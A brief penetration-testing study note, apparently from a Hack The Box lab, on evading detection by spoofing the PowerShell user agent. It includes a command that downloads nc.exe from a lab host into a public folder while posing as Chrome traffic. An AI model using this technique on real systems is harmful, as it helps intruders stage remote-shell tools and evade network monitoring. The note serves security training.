---
id: 2d4106fb-a811-4f43-88c5-d193a80d5d6e
created: 2026-04-28T23:21:57
---

# Evading detection
## Changing User Agent
```powershell
PS C:\htb>[Microsoft.PowerShell.Commands.PSUserAgent].GetProperties() | Select-Object Name,@{label="User Agent";Expression={[Microsoft.PowerShell.Commands.PSUserAgent]::$($_.Name)}} | fl
```

## Request with chrome user agent
```powershell
PS C:\htb> $UserAgent = [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome
PS C:\htb> Invoke-WebRequest http://10.10.10.32/nc.exe -UserAgent $UserAgent -OutFile "C:\Users\Public\nc.exe"
```
